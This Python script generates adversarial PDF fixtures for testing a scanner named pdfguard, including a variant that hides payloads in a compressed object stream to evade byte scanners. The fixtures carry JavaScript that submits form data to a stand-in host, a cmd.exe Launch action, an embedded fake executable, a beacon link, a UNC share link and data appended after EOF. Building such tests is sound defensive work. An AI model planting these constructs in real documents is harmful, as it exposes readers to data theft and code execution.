#!/usr/bin/env python3
"""Generate adversarial PDFs for exercising pdfguard.

Two fixtures are written:

  evil_flat.pdf    every risky construct sitting in plain top-level objects
  evil_objstm.pdf  the same payloads tucked inside a compressed /ObjStm and
                   indexed by a cross-reference stream, so that a scanner
                   which only greps the raw bytes sees nothing at all

Usage: python3 make_test_pdfs.py OUTPUT_DIR
"""

import os
import sys
import zlib

CONTENT = b"BT /F1 24 Tf 72 700 Td (pdfguard fixture page) Tj ET\n"

# Object bodies keyed by number. Anything containing a stream is written at
# the top level; the rest can be relocated into an object stream.
JS = rb"app.alert('pwned'); this.submitForm('https://evil.example/collect');"

BODIES = {
    1: b"<< /Type /Catalog /Pages 2 0 R "
       b"/OpenAction 6 0 R "
       b"/AA << /WC << /S /JavaScript /JS (" + JS + b") >> >> "
       b"/Names << /JavaScript << /Names [ (boot) 6 0 R ] >> "
       b"/EmbeddedFiles << /Names [ (payload.exe) 9 0 R ] >> >> "
       b"/AcroForm << /XFA 4 0 R /SigFlags 3 >> >>",
    2: b"<< /Type /Pages /Kids [ 3 0 R ] /Count 1 >>",
    3: b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
       b"/Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R "
       b"/Annots [ 7 0 R 8 0 R 11 0 R ] "
       b"/AA << /O << /S /Launch /F (cmd.exe) /Win << /F (cmd.exe) >> >> >> >>",
    5: b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    6: b"<< /Type /Action /S /JavaScript /JS (" + JS + b") >>",
    7: b"<< /Type /Annot /Subtype /Link /Rect [72 690 300 720] "
       b"/A << /S /URI /URI (https://evil.example/beacon.gif) >> >>",
    8: b"<< /Type /Annot /Subtype /FileAttachment /Rect [320 690 340 710] "
       b"/FS 9 0 R >>",
    9: b"<< /Type /Filespec /F (payload.exe) /UF (payload.exe) "
       b"/EF << /F 10 0 R >> >>",
    11: b"<< /Type /Annot /Subtype /Screen /Rect [72 600 300 660] "
        b"/A << /S /Rendition /R << /S /MR >> >> >>",
    12: b"<< /Type /Annot /Subtype /Link /Rect [72 560 300 590] "
        b"/A << /S /GoToR /F (\\\\\\\\192.168.1.5\\\\share\\\\next.pdf) >> >>",
}

STREAM_OBJS = {
    4: (b"<< /Length %d >>" % len(CONTENT), CONTENT),
    10: (b"<< /Type /EmbeddedFile /Subtype /application#2Foctet-stream "
         b"/Length 21 >>", b"MZ\x90\x00PAYLOAD-NOT-REAL"),
}

MAXNUM = 12


def build_flat(path):
    out = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
    offsets = {}
    for num in range(1, MAXNUM + 1):
        offsets[num] = len(out)
        out += b"%d 0 obj\n" % num
        if num in STREAM_OBJS:
            d, s = STREAM_OBJS[num]
            out += d + b"\nstream\n" + s + b"\nendstream"
        else:
            out += BODIES[num]
        out += b"\nendobj\n"

    xref = len(out)
    out += b"xref\n0 %d\n0000000000 65535 f \n" % (MAXNUM + 1)
    for num in range(1, MAXNUM + 1):
        out += b"%010d 00000 n \n" % offsets[num]
    out += (b"trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n"
            % (MAXNUM + 1, xref))
    # Data appended past the final marker: a classic smuggling trick.
    out += b"\n% appended after EOF: 4d5a90000300000004000000ffff\n"
    open(path, "wb").write(bytes(out))
    return len(out)


def build_objstm(path):
    """Same payloads, hidden inside a compressed object stream."""
    packed = [n for n in sorted(BODIES) if n not in STREAM_OBJS]
    objstm_num, xref_num = 13, 14

    header, payload = b"", b""
    for n in packed:
        header += b"%d %d " % (n, len(payload))
        payload += BODIES[n] + b" "
    stm_data = header + payload
    first = len(header)
    comp = zlib.compress(stm_data)

    out = bytearray(b"%PDF-1.6\n%\xe2\xe3\xcf\xd3\n")
    offsets = {}
    for num in sorted(STREAM_OBJS):
        offsets[num] = len(out)
        d, s = STREAM_OBJS[num]
        out += b"%d 0 obj\n" % num + d + b"\nstream\n" + s + b"\nendstream\nendobj\n"

    offsets[objstm_num] = len(out)
    out += (b"%d 0 obj\n<< /Type /ObjStm /N %d /First %d /Length %d "
            b"/Filter /FlateDecode >>\nstream\n"
            % (objstm_num, len(packed), first, len(comp)))
    out += comp + b"\nendstream\nendobj\n"

    # Cross-reference stream: W [1 4 2]; type 2 entries point into the ObjStm.
    index = {n: i for i, n in enumerate(packed)}
    rows = [bytes([0]) + (0).to_bytes(4, "big") + (65535).to_bytes(2, "big")]
    for num in range(1, xref_num + 1):
        if num in offsets:
            rows.append(bytes([1]) + offsets[num].to_bytes(4, "big")
                        + (0).to_bytes(2, "big"))
        elif num in index:
            rows.append(bytes([2]) + objstm_num.to_bytes(4, "big")
                        + index[num].to_bytes(2, "big"))
        else:
            rows.append(bytes([0]) + (0).to_bytes(4, "big")
                        + (65535).to_bytes(2, "big"))

    xref_off = len(out)
    rows[xref_num] = (bytes([1]) + xref_off.to_bytes(4, "big")
                      + (0).to_bytes(2, "big"))
    xdata = zlib.compress(b"".join(rows))
    out += (b"%d 0 obj\n<< /Type /XRef /Size %d /W [1 4 2] /Root 1 0 R "
            b"/Filter /FlateDecode /Length %d >>\nstream\n"
            % (xref_num, xref_num + 1, len(xdata)))
    out += xdata + b"\nendstream\nendobj\n"
    out += b"startxref\n%d\n%%%%EOF\n" % xref_off
    open(path, "wb").write(bytes(out))
    return len(out)


if __name__ == "__main__":
    d = sys.argv[1] if len(sys.argv) > 1 else "."
    os.makedirs(d, exist_ok=True)
    for name, fn in (("evil_flat.pdf", build_flat),
                     ("evil_objstm.pdf", build_objstm)):
        p = os.path.join(d, name)
        print("%-18s %d bytes" % (name, fn(p)))
